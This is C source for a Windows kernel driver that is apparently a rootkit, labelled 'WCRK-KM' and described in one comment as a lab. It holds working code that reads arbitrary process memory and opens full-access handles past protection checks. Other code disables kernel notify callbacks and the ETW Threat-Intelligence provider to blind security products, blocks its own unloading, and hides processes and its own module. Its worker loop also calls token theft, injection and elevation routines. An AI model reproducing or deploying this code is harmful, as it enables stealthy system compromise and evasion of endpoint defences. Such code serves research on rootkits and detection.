typedef struct _KM_HANDLE_IO { ULONG st; ULONG access; ULONG64 handle; } KM_HANDLE_IO;
typedef struct _KM_HANDLE_REQ { ULONG pid; ULONG access; } KM_HANDLE_REQ;

typedef struct _KM_READ_REQ { ULONG pid; ULONG size; ULONG64 addr; } KM_READ_REQ;
typedef struct _KM_READ_IO { ULONG st; ULONG got; ULONG64 base; ULONG64 addr; UCHAR data[1024]; } KM_READ_IO;

NTSYSAPI PVOID NTAPI PsGetProcessSectionBaseAddress(PEPROCESS);

static VOID KmReadRemote(const KM_READ_REQ* req, KM_READ_IO* o)
{
    RtlZeroMemory(o, sizeof(*o));
    if (req->size > sizeof(o->data)) { o->st = 0xC000000D; return; }
    PEPROCESS proc = NULL;
    NTSTATUS s = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)req->pid, &proc);
    if (!NT_SUCCESS(s)) { o->st = (ULONG)s; return; }
    ULONG64 base = (ULONG64)(ULONG_PTR)PsGetProcessSectionBaseAddress(proc);
    o->base = base;
    ULONG64 addr = req->addr ? req->addr : base;
    o->addr = addr;
    if (req->size && addr) {
        KAPC_STATE apc;
        KeStackAttachProcess(proc, &apc);
        __try {
            ProbeForRead((PVOID)(ULONG_PTR)addr, req->size, 1);
            RtlCopyMemory(o->data, (PVOID)(ULONG_PTR)addr, req->size);
            o->got = req->size;
            o->st = 0;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            o->st = (ULONG)GetExceptionCode();
        }
        KeUnstackDetachProcess(&apc);
    }
    ObDereferenceObject(proc);
}

/* Open a process from kernel side.  ObReference+ObOpenObjectByPointer(KernelMode)
   rather than ZwOpenProcess: ZwOpenProcess validates the OBJECT_ATTRIBUTES pointer
   against the caller's PreviousMode, and inside the win32k syscall path the hook
   runs with PreviousMode == UserMode, so kernel-stack pointers raise an exception
   (seen as the output buffer being echoed back, ~5 of 8 calls) and the PPL check
   applies; ObOpenObjectByPointer with AccessMode=KernelMode is deterministic: no
   probe, no access check, handle lands in the current process (HandleAttributes 0,
   no OBJ_KERNEL_HANDLE) so user mode can use it. */
static VOID KmHandleOpen(ULONG pid, ULONG access, KM_HANDLE_IO* o, ULONG* stage)
{
    if (stage) *stage = 0x201;
    RtlZeroMemory(o, sizeof(*o));
    ULONG acc = access ? access : PROCESS_ALL_ACCESS;
    o->access = acc;
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (stage) *stage = 0x202;
    if (!NT_SUCCESS(st)) { o->st = (ULONG)st; return; }
    if (stage) *stage = 0x203;
    HANDLE h = NULL;
    st = ObOpenObjectByPointer(proc, 0, NULL, acc, *PsProcessType, KernelMode, &h);
    if (stage) *stage = 0x204;
    ObDereferenceObject(proc);
    o->st = (ULONG)st;
    o->handle = NT_SUCCESS(st) ? (ULONG64)(ULONG_PTR)h : 0;
    if (stage) *stage = 0x205;
}

/* commands 2/3 of the syscall channel: same code paths as IOCTL_KM_READ and
   IOCTL_KM_HANDLE, so the device no longer has to exist (DevOn=0) */
static VOID KmCommExtra(ULONG cmd, KM_COMM_IO* io)
{
    if (cmd == 2) {
        KM_READ_REQ req;
        RtlCopyMemory(&req, io->data, sizeof(req));
        io->result = 0x101;
        KmReadRemote(&req, (KM_READ_IO*)io->data);
        io->result = 0x102;
    } else if (cmd == 3) {
        KM_HANDLE_REQ req;
        RtlCopyMemory(&req, io->data, sizeof(req));
        KmHandleOpen(req.pid, req.access, (KM_HANDLE_IO*)io->data, &io->result);
    }
}

static UCHAR KmUp(UCHAR c) { return (c >= 'a' && c <= 'z') ? (UCHAR)(c - 32) : c; }

static BOOLEAN KmAsciiHas(const UCHAR* hay, const char* needle)
{
    for (ULONG i = 0; hay[i]; i++) {
        ULONG j = 0;
        while (needle[j] && hay[i + j] && KmUp(hay[i + j]) == (UCHAR)needle[j]) j++;
        if (!needle[j]) return TRUE;
    }
    return FALSE;
}

/* AuxKlibQueryModuleInformation: the enumeration source ARKs use as an alternative
   to SystemModuleInformation; reports total modules and any wincache/wcboot hit */
static VOID KmFillAux(KM_AUX_INFO* a)
{
    RtlZeroMemory(a, sizeof(*a));
    if (!g_auxOk) { a->status = 1; return; }
    ULONG size = 0;
    NTSTATUS ast = AuxKlibQueryModuleInformation(&size, sizeof(AUX_MODULE_EXTENDED_INFO), NULL);
    a->status = (ULONG)ast;
    if (!NT_SUCCESS(ast) || size == 0) return;
    PVOID buf = ExAllocatePool2(POOL_FLAG_PAGED, size + sizeof(AUX_MODULE_EXTENDED_INFO), 'kmau');
    if (!buf) { a->status = 2; return; }
    ULONG size2 = size;
    ast = AuxKlibQueryModuleInformation(&size2, sizeof(AUX_MODULE_EXTENDED_INFO), buf);
    a->status = (ULONG)ast;
    if (NT_SUCCESS(ast) && size2 >= sizeof(AUX_MODULE_EXTENDED_INFO)) {
        AUX_MODULE_EXTENDED_INFO* mi = (AUX_MODULE_EXTENDED_INFO*)buf;
        ULONG n = size2 / sizeof(AUX_MODULE_EXTENDED_INFO);
        a->count = n;
        for (ULONG i = 0; i < n; i++) {
            const UCHAR* fn = mi[i].FullPathName;
            if (KmAsciiHas(fn, "wincache") || KmAsciiHas(fn, "wcboot")) {
                a->found++;
                if (a->found == 1) { for (ULONG k = 0; k < 63 && fn[k]; k++) a->foundName[k] = fn[k]; }
            }
        }
    }
    ExFreePoolWithTag(buf, 'kmau');
}

/* True only for a LocalSystem primary token or one that carries the
   Administrators group (elevated admin).  Kernel-allocated buffers from
   SeQueryInformationToken live in paged pool: caller runs at PASSIVE_LEVEL. */
static BOOLEAN KmCallerIsPrivileged(VOID)
{
    BOOLEAN ok = FALSE;
    PACCESS_TOKEN tok = PsReferencePrimaryToken(PsGetCurrentProcess());
    if (!tok) return FALSE;
    PTOKEN_USER tu = NULL;
    if (NT_SUCCESS(SeQueryInformationToken(tok, TokenUser, (PVOID*)&tu)) && tu) {
        if (RtlEqualSid(tu->User.Sid, SeExports->SeLocalSystemSid)) ok = TRUE;
        ExFreePool(tu);
    }
    if (!ok) {
        PTOKEN_GROUPS tg = NULL;
        if (NT_SUCCESS(SeQueryInformationToken(tok, TokenGroups, (PVOID*)&tg)) && tg) {
            for (ULONG i = 0; i < tg->GroupCount; i++) {
                if (RtlEqualSid(tg->Groups[i].Sid, SeExports->SeAliasAdminsSid)) { ok = TRUE; break; }
            }
            ExFreePool(tg);
        }
    }
    PsDereferencePrimaryToken(tok);
    return ok;
}

static NTSTATUS KmDispatch(PDEVICE_OBJECT dev, PIRP irp)
{
    UNREFERENCED_PARAMETER(dev);
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(irp);
    NTSTATUS st = STATUS_SUCCESS;
    ULONG outLen = 0;

    /* Authorization gate for the control device.  The device SDDL set by
       IoCreateDeviceSecure already limits opening it to LocalSystem and
       Administrators; this check repeats the requirement inside the dispatch
       path so a handle duplicated/inherited from a privileged context is not
       enough for a standard user.  CREATE and DEVICE_CONTROL arrive on the
       caller's thread at PASSIVE_LEVEL, where SeQueryInformationToken is legal. */
    if ((sp->MajorFunction == IRP_MJ_CREATE || sp->MajorFunction == IRP_MJ_DEVICE_CONTROL) && !KmCallerIsPrivileged()) {
        st = STATUS_ACCESS_DENIED;
        irp->IoStatus.Status = st;
        irp->IoStatus.Information = 0;
        IoCompleteRequest(irp, IO_NO_INCREMENT);
        return st;
    }

    if (sp->MajorFunction == IRP_MJ_CREATE || sp->MajorFunction == IRP_MJ_CLOSE) {
        st = STATUS_SUCCESS;
    } else if (sp->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        ULONG code = sp->Parameters.DeviceIoControl.IoControlCode;
        if (code == IOCTL_KM_STATUS) {
            if (sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_STATUS)) {
                KmFillStatus((KM_STATUS*)irp->AssociatedIrp.SystemBuffer);
                outLen = sizeof(KM_STATUS);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else if (code == IOCTL_KM_PPL) {
            if (sp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(ULONG) &&
                sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_PPL_INFO)) {
                KM_PPL_INFO* o = (KM_PPL_INFO*)irp->AssociatedIrp.SystemBuffer;
                ULONG qpid = o->pid;
                PEPROCESS qp = NULL;
                o->ok = 0; o->prot = 0; o->sig = 0; o->sec = 0;
                if (g_protOff && NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)qpid, &qp))) {
                    o->ok = 1;
                    o->prot = *(UCHAR*)((PUCHAR)qp + g_protOff);
                    o->sig  = *(UCHAR*)((PUCHAR)qp + g_sigOff);
                    o->sec  = *(UCHAR*)((PUCHAR)qp + g_secOff);
                    ObDereferenceObject(qp);
                }
                outLen = sizeof(KM_PPL_INFO);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else if (code == IOCTL_KM_AUX) {
            if (sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_AUX_INFO)) {
                KmFillAux((KM_AUX_INFO*)irp->AssociatedIrp.SystemBuffer);
                outLen = sizeof(KM_AUX_INFO);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else if (code == IOCTL_KM_READ) {
            if (sp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(KM_READ_REQ) &&
                sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_READ_IO)) {
                KM_READ_REQ req;
                RtlCopyMemory(&req, irp->AssociatedIrp.SystemBuffer, sizeof(req));
                KmReadRemote(&req, (KM_READ_IO*)irp->AssociatedIrp.SystemBuffer);
                outLen = sizeof(KM_READ_IO);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else if (code == IOCTL_KM_HANDLE) {
            if (sp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(KM_HANDLE_REQ) &&
                sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_HANDLE_IO)) {
                KM_HANDLE_REQ r;
                RtlCopyMemory(&r, irp->AssociatedIrp.SystemBuffer, sizeof(r));
                KmHandleOpen(r.pid, r.access, (KM_HANDLE_IO*)irp->AssociatedIrp.SystemBuffer, NULL);
                outLen = sizeof(KM_HANDLE_IO);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else if (code == IOCTL_KM_RELOAD) {
            KmReloadPolicy();
            KmApplyProcHiding();
        } else if (code == IOCTL_KM_SET_OFF) {
            if (sp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(ULONG)) {
                ULONG newOff = *(ULONG*)irp->AssociatedIrp.SystemBuffer;
                KmUnhideAll();
                g_apLinksOff = newOff;
            } else st = STATUS_BUFFER_TOO_SMALL;
        } else if (code == IOCTL_KM_DUMP) {
            if (sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_DUMP)) {
                KM_DUMP* d = (KM_DUMP*)irp->AssociatedIrp.SystemBuffer;
                RtlZeroMemory(d, sizeof(*d));
                d->linksOff = g_apLinksOff;
                if (g_apLinksOff && PsInitialSystemProcess && MmIsAddressValid(PsInitialSystemProcess)) {
                    PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
                    PLIST_ENTRY cur = head->Flink;
                    ULONG n = 0;
                    while (cur && cur != head && n < 200 && n < 500) {
                        if (!KmIsKernelPtr(cur) || !MmIsAddressValid(cur)) break;
                        PEPROCESS p = (PEPROCESS)((PUCHAR)cur - g_apLinksOff);
                        if (!MmIsAddressValid(p)) break;
                        d->items[n].pid = (ULONG)(ULONG_PTR)PsGetProcessId(p);
                        PCHAR nm = PsGetProcessImageFileName(p);
                        if (nm && MmIsAddressValid(nm)) {
                            for (ULONG k = 0; k < 15 && nm[k]; k++) d->items[n].name[k] = nm[k];
                        }
                        n++;
                        cur = cur->Flink;
                    }
                    d->count = n;
                }
                d->candCount = KmScanCandidates(d);
                {
                    ULONG off = 0x1d8;
                    PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)PsInitialSystemProcess + off);
                    if (!KmIsKernelPtr(head->Flink)) d->vReason = 1;
                    else if (!MmIsAddressValid(head->Flink)) d->vReason = 2;
                    else if (head->Flink->Blink != head) d->vReason = 3;
                    else {
                        PLIST_ENTRY cur = head->Flink;
                        for (ULONG n = 0; n < 500 && cur != head; n++) {
                            if (!KmIsKernelPtr(cur) || !MmIsAddressValid(cur)) { d->vBad++; d->vReason = 10; break; }
                            PEPROCESS p = (PEPROCESS)((PUCHAR)cur - off);
                            if (!MmIsAddressValid(p)) { d->vBad++; d->vReason = 11; break; }
                            HANDLE pid = PsGetProcessId(p);
                            if ((ULONG_PTR)pid >= 0x200000) { d->vBad++; d->vReason = 12; d->vBadPid = (ULONG)(ULONG_PTR)pid; break; }
                            PCHAR nm = PsGetProcessImageFileName(p);
                            if (nm && MmIsAddressValid(nm) && nm[0] >= 0x20 && nm[0] < 0x7f) d->vGood++;
                            if (!KmIsKernelPtr(cur->Flink)) { d->vBad++; d->vReason = 13; break; }
                            cur = cur->Flink;
                        }
                    }
                }
                outLen = sizeof(KM_DUMP);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else if (code == IOCTL_KM_CID) {
            if (sp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(KM_CID_INFO)) {
                KM_CID_INFO* c = (KM_CID_INFO*)irp->AssociatedIrp.SystemBuffer;
                RtlZeroMemory(c, sizeof(*c));
                c->found = g_cidTable ? 1 : 0;
                c->thHid = g_cidThHid;
                c->saveN = g_cidSaveN;
                c->err = g_cidErr;
                c->tries = g_cidScheme; c->cand = g_cidCand; c->entry = g_cidEntry;
                c->dec = g_cidDec; c->noHead = g_cidNoHead;
                c->lastDec = g_cidLastDec; c->lastExp = g_cidLastExp;
                c->mods = g_cidMods; c->lv0 = g_cidLvlCnt[0]; c->lv1 = g_cidLvlCnt[1]; c->lv2 = g_cidLvlCnt[2];
                c->scanBase = g_cidScanBase; c->size0 = g_cidSizes[0]; c->size1 = g_cidSizes[1];
                c->decNZ = g_cidDecNZ; c->var = g_cidVar; c->nzN = g_cidNZN;
                c->nz0 = g_cidNZ[0]; c->nz1 = g_cidNZ[1];
                c->decoy = (ULONG64)(ULONG_PTR)g_cidDecoy;
                if (g_cidTable) {
                    c->table = (ULONG64)(ULONG_PTR)g_cidTable;
                    c->level = (ULONG)(*(ULONG_PTR*)((PUCHAR)g_cidTable + 8) & 3);
                    PUCHAR e4 = KmCidEntry(g_cidTable, 4);
                    c->okSys = (e4 && KmCidDecode(*(volatile ULONG64*)e4) == (ULONG64)(ULONG_PTR)PsInitialSystemProcess) ? 1 : 0;
                    PEPROCESS me = PsGetCurrentProcess();
                    ULONG myPid = (ULONG)(ULONG_PTR)PsGetProcessId(me);
                    c->myPid = myPid;
                    PUCHAR em = KmCidEntry(g_cidTable, myPid);
                    if (em) {
                        c->myEntryOk = 1;
                        c->myLo = *(volatile ULONG64*)em;
                        c->myDecoded = KmCidDecode(c->myLo);
                        c->myExpected = (ULONG64)(ULONG_PTR)me;
                    }
                }
                outLen = sizeof(KM_CID_INFO);
            } else {
                st = STATUS_BUFFER_TOO_SMALL;
            }
        } else {
            st = STATUS_INVALID_DEVICE_REQUEST;
        }
    } else {
        st = STATUS_INVALID_DEVICE_REQUEST;
    }

    irp->IoStatus.Status = st;
    irp->IoStatus.Information = outLen;
    IoCompleteRequest(irp, IO_NO_INCREMENT);
    return st;
}

/* BlindOn: silence the Ps* notify callback delivery. The callbacks registered
   by other modules stay registered, the kernel just stops walking the arrays
   (PspNotifyEnableMask = 0). The mask is a global in ntoskrnl data with no
   export; it is located by scanning the code next to the ps notify exports:
   every PsSet*NotifyRoutine stub path tests the mask with
   "mov eax, [rip+X] ; test al, imm8", so the operand of that pair is the mask. */
static PVOID KmKernelBaseEx(VOID)
{
    PLIST_ENTRY head = KmLoadedModuleHead();
    if (!head) return NULL;
    for (PLIST_ENTRY cur = head->Flink; cur && cur != head; cur = cur->Flink) {
        PKLDR_ENTRY e = (PKLDR_ENTRY)cur;
        if (e->BaseDllName.Buffer && e->BaseDllName.Length >= 12 * sizeof(WCHAR) &&
            KmEqI(e->BaseDllName.Buffer, L"ntoskrnl.exe", 12))
            return e->DllBase;
    }
    return NULL;
}

static PVOID KmKernelExport(PCSTR name)
{
    PVOID base = KmKernelBaseEx();
    PVOID found = NULL;
    if (!base) return NULL;
    __try {
        PUCHAR b = (PUCHAR)base;
        if (*(USHORT*)b != IMAGE_DOS_SIGNATURE) return NULL;
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(b + ((PIMAGE_DOS_HEADER)b)->e_lfanew);
        PIMAGE_EXPORT_DIRECTORY ed = (PIMAGE_EXPORT_DIRECTORY)(b + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
        PULONG names = (PULONG)(b + ed->AddressOfNames);
        PUSHORT ords = (PUSHORT)(b + ed->AddressOfNameOrdinals);
        PULONG funcs = (PULONG)(b + ed->AddressOfFunctions);
        for (ULONG i = 0; i < ed->NumberOfNames && !found; i++) {
            PCCH fn = (PCCH)(b + names[i]);
            ULONG k = 0;
            while (name[k] && fn[k] == name[k]) k++;
            if (!name[k]) found = (PVOID)(b + funcs[ords[i]]);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { found = NULL; }
    return found;
}

static ULONG* KmFindNotifyMask(VOID)
{
    static PCSTR names[] = {
        "PsSetLoadImageNotifyRoutine",
        "PsSetLoadImageNotifyRoutineEx",
        "PsSetCreateProcessNotifyRoutineEx",
        "PsSetCreateProcessNotifyRoutineEx2",
        "PsSetCreateProcessNotifyRoutine",
        "PsSetCreateThreadNotifyRoutine",
        "PsSetCreateThreadNotifyRoutineEx",
    };
    for (ULONG k = 0; k < ARRAYSIZE(names); k++) {
        PUCHAR fn = (PUCHAR)KmKernelExport(names[k]);
        if (!fn) continue;
        __try {
            for (ULONG i = 0; i < 0x250; i++) {
                if (fn[i] == 0x8B && fn[i + 1] == 0x05 && fn[i + 6] == 0xA8) {
                    LONG rel = *(LONG*)(fn + i + 2);
                    PULONG t = (PULONG)(fn + i + 6 + rel);
                    if (KmIsKernelPtr(t) && *t <= 0xFFu) { g_blindErr = 0; return t; }
                }
            }
        } __except (EXCEPTION_EXECUTE_HANDLER) { g_blindErr = 4; }
    }
    g_blindErr = 3;
    return NULL;
}

static VOID KmBlindSync(VOID)
{
    BOOLEAN want = (g_polLoaded != 0) && KPOL->blind;
    if (want) {
        if (!g_maskPtr) g_maskPtr = KmFindNotifyMask();
        if (g_maskPtr && !g_blindApplied) {
            g_maskOrig = *g_maskPtr;
            g_blindApplied = TRUE;
            DbgPrint("[WCRK-KM] blind on: mask %p orig 0x%X\n", g_maskPtr, g_maskOrig);
        }
        if (g_maskPtr) *g_maskPtr = 0;  /* re-applied every tick: a new registration sets a bit again */
    } else if (g_blindApplied && g_maskPtr) {
        *g_maskPtr = g_maskOrig;
        g_blindApplied = FALSE;
        DbgPrint("[WCRK-KM] blind off: mask restored 0x%X\n", g_maskOrig);
    }
}

/* SelfProtect: drop DriverObject->DriverUnload so SCM cannot unload the driver
   (the registry side denies writes/deletes on the service key). Restored as
   soon as the policy says so, which is what lets the lab clean up. */
static VOID KmSelfProtSync(VOID)
{
    BOOLEAN want = (g_polLoaded != 0) && KPOL->enabled && KPOL->selfProt;
    if (want && !g_selfApplied) {
        if (g_driver) g_driver->DriverUnload = NULL;
        g_selfApplied = TRUE;
        DbgPrint("[WCRK-KM] selfprot on\n");
    } else if (!want && g_selfApplied) {
        if (g_driver) g_driver->DriverUnload = KmDriverUnload;
        g_selfApplied = FALSE;
        DbgPrint("[WCRK-KM] selfprot off\n");
    }
}

/* the data scan dereferences pointers taken out of memory, so validity is
   checked without letting the CPU fault: MmIsAddressValid walks the PTE and
   returns FALSE instead of raising an exception (the __try flavor proved
   unreliable here). */
static BOOLEAN KmReadQword(ULONGLONG addr, ULONGLONG* out)
{
    if (!addr || (addr & 7)) return FALSE;
    if ((addr & 0xFFF) > 0xFF8) return FALSE;
    if (!MmIsAddressValid((PVOID)addr)) return FALSE;
    *out = *(volatile ULONGLONG*)addr;
    return TRUE;
}

/* EtwTiOn: find nt!EtwThreatIntProvRegHandle without symbols.
   The global lives in ntoskrnl data and points at an ETW_REG_ENTRY; its
   GuidEntry (+0x20) is an ETW_GUID_ENTRY that carries the Threat-Intelligence
   provider GUID in its first bytes. So: walk the non-executable sections for a
   qword that dereferences into a struct containing that GUID. The init code
   that references it sits in INIT, which is discarded after boot, so the scan
   goes through the data instead of through the registration site. */
static PVOID* KmFindEtwTiHandle(VOID)
{
    PUCHAR base = (PUCHAR)KmKernelBaseEx();
    PVOID* res = NULL;
    ULONG nsec = 0, imgSize = 0;
    PIMAGE_SECTION_HEADER sec = NULL;
    if (!base) { g_etwErr = 1; return NULL; }
    __try {
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + ((PIMAGE_DOS_HEADER)base)->e_lfanew);
        sec = IMAGE_FIRST_SECTION(nt);
        nsec = nt->FileHeader.NumberOfSections;
        imgSize = nt->OptionalHeader.SizeOfImage;
    } __except (EXCEPTION_EXECUTE_HANDLER) { nsec = 0; }
    if (!nsec || !sec) { g_etwErr = 2; return NULL; }

    for (ULONG si = 0; si < nsec && !res; si++) {
        if (!MmIsAddressValid(&sec[si])) continue;
        if (!(sec[si].Characteristics & IMAGE_SCN_MEM_READ) || (sec[si].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        ULONG ssz = sec[si].Misc.VirtualSize;
        if (ssz < 0x2000) continue;
        if (ssz > 0x400000) ssz = 0x400000;
        PUCHAR sva = base + sec[si].VirtualAddress;
        for (ULONG off = 0; off + 8 <= ssz && !res; off += 8) {
            ULONGLONG cand = 0;
            if (!KmReadQword((ULONGLONG)(sva + off), &cand)) continue;
            if (cand < 0xFFFF800000000000ULL) continue;
            if (cand >= (ULONGLONG)base && cand < (ULONGLONG)base + imgSize) continue;
            ULONGLONG ge = 0;
            if (!KmReadQword(cand + 0x20, &ge)) continue;
            if (ge < 0xFFFF800000000000ULL) continue;
            UCHAR buf[0x100];
            BOOLEAN ok = TRUE;
            for (ULONG q = 0; q < sizeof(buf); q += 8) {
                ULONGLONG w = 0;
                if (!KmReadQword(ge + q, &w)) { ok = FALSE; break; }
                RtlCopyMemory(buf + q, &w, 8);
            }
            if (!ok) continue;
            for (ULONG j = 0; j + 16 <= sizeof(buf); j++) {
                if (RtlCompareMemory(g_tiGuid, buf + j, 16) == 16) {
                    res = (PVOID*)(sva + off);
                    g_etwEntry = (ULONGLONG)cand;
                    g_etwGuid = (ULONGLONG)ge;
                    g_etwErr = 0;
                    break;
                }
            }
        }
    }
    if (!res) { if (g_etwErr == 0) g_etwErr = 3; }
    else DbgPrint("[WCRK-KM] etwti: handle var %p entry %p guid %p\n", res, (PVOID)g_etwEntry, (PVOID)g_etwGuid);
    return res;
}

static ULONG KmEtwEnRead(VOID)
{
    ULONG v = 0;
    if (g_etwGuid) {
        __try { v = *(PULONG)((PUCHAR)g_etwGuid + 0x60); } __except (EXCEPTION_EXECUTE_HANDLER) { v = 0; }
    }
    return v;
}

static VOID KmEtwTiSync(VOID)
{
    BOOLEAN want = (g_polLoaded != 0) && KPOL->etwTi;
    if (want) {
        if (!g_etwVar) g_etwVar = KmFindEtwTiHandle();
        if (!g_etwVar) return;
        if (!g_etwApplied) {
            g_etwOrig = *g_etwVar;
            g_etwApplied = TRUE;
            DbgPrint("[WCRK-KM] etwti on: var %p handle %p\n", g_etwVar, g_etwOrig);
        }
        if (*g_etwVar != NULL) *g_etwVar = NULL;
        g_etwEn = KmEtwEnRead();
    } else if (g_etwApplied && g_etwVar) {
        if (*g_etwVar == NULL) *g_etwVar = g_etwOrig;
        g_etwApplied = FALSE;
        DbgPrint("[WCRK-KM] etwti off: handle restored %p\n", g_etwOrig);
    }
}

/* Callbacks are only registered while the policy is active: an ARK enumerates
   the callback arrays, so an idle driver keeps them empty. */
static VOID KmSyncCallbacks(VOID)
{
    BOOLEAN on = (g_polLoaded != 0) && KPOL->enabled;
    if (on && !g_regCbOn) KmRegisterRegCallback();
    else if (!on && g_regCbOn) {
        CmUnRegisterCallback(g_regCookie);
        g_regCbOn = FALSE;
        DbgPrint("[WCRK-KM] reg callback removed (State=0)\n");
    }
    if (on && KPOL->ob && !g_objCbOn) KmRegisterObCallbacks();
    else if (!on && g_objCbOn) {
        ObUnRegisterCallbacks(g_objCbHandle);
        g_objCbHandle = NULL;
        g_objCbOn = FALSE;
        DbgPrint("[WCRK-KM] ob callback removed (State=0)\n");
    }
}

/* Named control device: exists ONLY while the policy says DevOn=1.  Default
   (no Parameters key, or DevOn absent) is no device and no symlink, so the
   object-manager namespace has no \Device\WincacheKm to enumerate. */
static VOID KmDevSync(VOID)
{
    BOOLEAN want = (g_polLoaded != 0) && KPOL->dev;
    if (want && !g_device) {
        UNICODE_STRING devName, link;
        RtlInitUnicodeString(&devName, KM_DEVICE_NAME);
        RtlInitUnicodeString(&link, KM_SYMLINK_NAME);
        PDEVICE_OBJECT dev = NULL;
        UNICODE_STRING sddl;
        RtlInitUnicodeString(&sddl, KM_DEV_SDDL);
        /* IoCreateDeviceSecure (WdmlibIoCreateDeviceSecure, wdmsec.lib) instead
           of IoCreateDevice: the device gets the SDDL above and, with
           FILE_DEVICE_SECURE_OPEN, the same DACL is applied on every open
           through the symlink.  Device class GUID is local, never published. */
        NTSTATUS st = IoCreateDeviceSecure(g_driver, 0, &devName, FILE_DEVICE_UNKNOWN,
                                           FILE_DEVICE_SECURE_OPEN, FALSE, &sddl,
                                           &g_kmDevClassGuid, &dev);
        if (NT_SUCCESS(st)) {
            IoCreateSymbolicLink(&link, &devName);
            /* when loaded through wcboot there is no IopReadyDeviceObjects to
               clear the flag, so do it here (harmless on the service path) */
            dev->Flags &= ~DO_DEVICE_INITIALIZING;
            g_device = dev;
            DbgPrint("[WCRK-KM] control device created (DevOn=1)\n");
        }
    } else if (!want && g_device) {
        UNICODE_STRING link;
        RtlInitUnicodeString(&link, KM_SYMLINK_NAME);
        IoDeleteSymbolicLink(&link);
        IoDeleteDevice(g_device);
        g_device = NULL;
        DbgPrint("[WCRK-KM] control device removed (DevOn=0)\n");
    }
}

/* worker */

static VOID KmWorkerThread(PVOID ctx)
{
    UNREFERENCED_PARAMETER(ctx);
    LARGE_INTEGER interval;
    interval.QuadPart = -250 * 1000 * 10; /* 250 ms */

    while (KeReadStateEvent(&g_stopEvt) == FALSE) {
        KmReloadPolicy();
        KmSyncCallbacks();
        KmDevSync();
        KmBlindSync();
        KmSelfProtSync();
        KmEtwTiSync();
        KmApplyProcHiding();
        KmApplyProtection();
        KmApplyTokenSteal();
        KmApplyInject();
        KmApplyElevate();
        KmApplyFullPrivs();
        /* CommPid/CommHandle identify one comm process.  A new process can
           publish before the tick that would have seen CommPid==0 (the values
           changed, not just went to zero), so compare the whole tuple and
           re-hook when it changed: otherwise the hook stays on the old,
           dead surface object and every command silently goes to the
           original function (measured: ~50% of back-to-back runs). */
        if (g_polLoaded && KPOL->commPid) {
            if (g_commHooked && (g_commInstPid != KPOL->commPid || g_commInstHandle != KPOL->commHandle)) {
                DbgPrint("[WCRK-KM] comm re-hook pid %lu -> %lu\n", g_commInstPid, KPOL->commPid);
                KmCommUninstall();
            }
            if (!g_commHooked) KmCommInstall(KPOL->commPid, KPOL->commHandle);
        } else if (g_commHooked) {
            KmCommUninstall();
            DbgPrint("[WCRK-KM] comm unhooked (CommPid cleared)\n");
        }
        if (g_polLoaded) {
            if (KPOL->wfp && !g_wfpActive) KmWfpInstall();
            else if (!KPOL->wfp && g_wfpActive) KmWfpUninstall();
        }
        if (g_selfLdrLinks == NULL && KmPolicyEnabled()) KmHideSelfModule();
        KeWaitForSingleObject(&g_stopEvt, Executive, KernelMode, FALSE, &interval);
    }

    PsTerminateSystemThread(STATUS_SUCCESS);
}

/* DriverEntry */

static VOID KmDriverUnload(PDRIVER_OBJECT drv)
{
    UNREFERENCED_PARAMETER(drv);
    KeSetEvent(&g_stopEvt, IO_NO_INCREMENT, FALSE);
    if (g_workerHandle) {
        KeWaitForSingleObject(g_worker, Executive, KernelMode, FALSE, NULL);
        ZwClose(g_workerHandle);
        g_workerHandle = NULL;
    }
    if (g_procNotifyOn) { PsSetCreateProcessNotifyRoutineEx(KmProcNotify, TRUE); g_procNotifyOn = FALSE; }
    if (g_loadNotifyOn) { PsRemoveLoadImageNotifyRoutine(KmLoadImageNotify); g_loadNotifyOn = FALSE; }
    KmCommUninstall();
    KmWfpUninstall();
    KmCidRestoreAll();
    if (g_regCbOn) { CmUnRegisterCallback(g_regCookie); g_regCbOn = FALSE; }
    if (g_objCbOn) { ObUnRegisterCallbacks(g_objCbHandle); g_objCbOn = FALSE; }
    if (g_filterOn && g_filter) { FltUnregisterFilter(g_filter); g_filter = NULL; g_filterOn = FALSE; }
    KmUnhideAll();
    KmRestoreProtection();
    KmRestoreTokenSteal();
    KmRestoreSelfModule();
    if (g_device) {
        UNICODE_STRING link;
        RtlInitUnicodeString(&link, KM_SYMLINK_NAME);
        IoDeleteSymbolicLink(&link);
        IoDeleteDevice(g_device);
        g_device = NULL;
    }
    DbgPrint("[WCRK-KM] unloaded\n");
}

NTSTATUS DriverEntry(PDRIVER_OBJECT drv, PUNICODE_STRING regPath)
{
    UNREFERENCED_PARAMETER(regPath);
    g_driver = drv;
    KmTrace(1);

    KeInitializeSpinLock(&g_polLock);
    KeInitializeEvent(&g_stopEvt, NotificationEvent, FALSE);
    RtlZeroMemory(&g_polBufs, sizeof(g_polBufs));

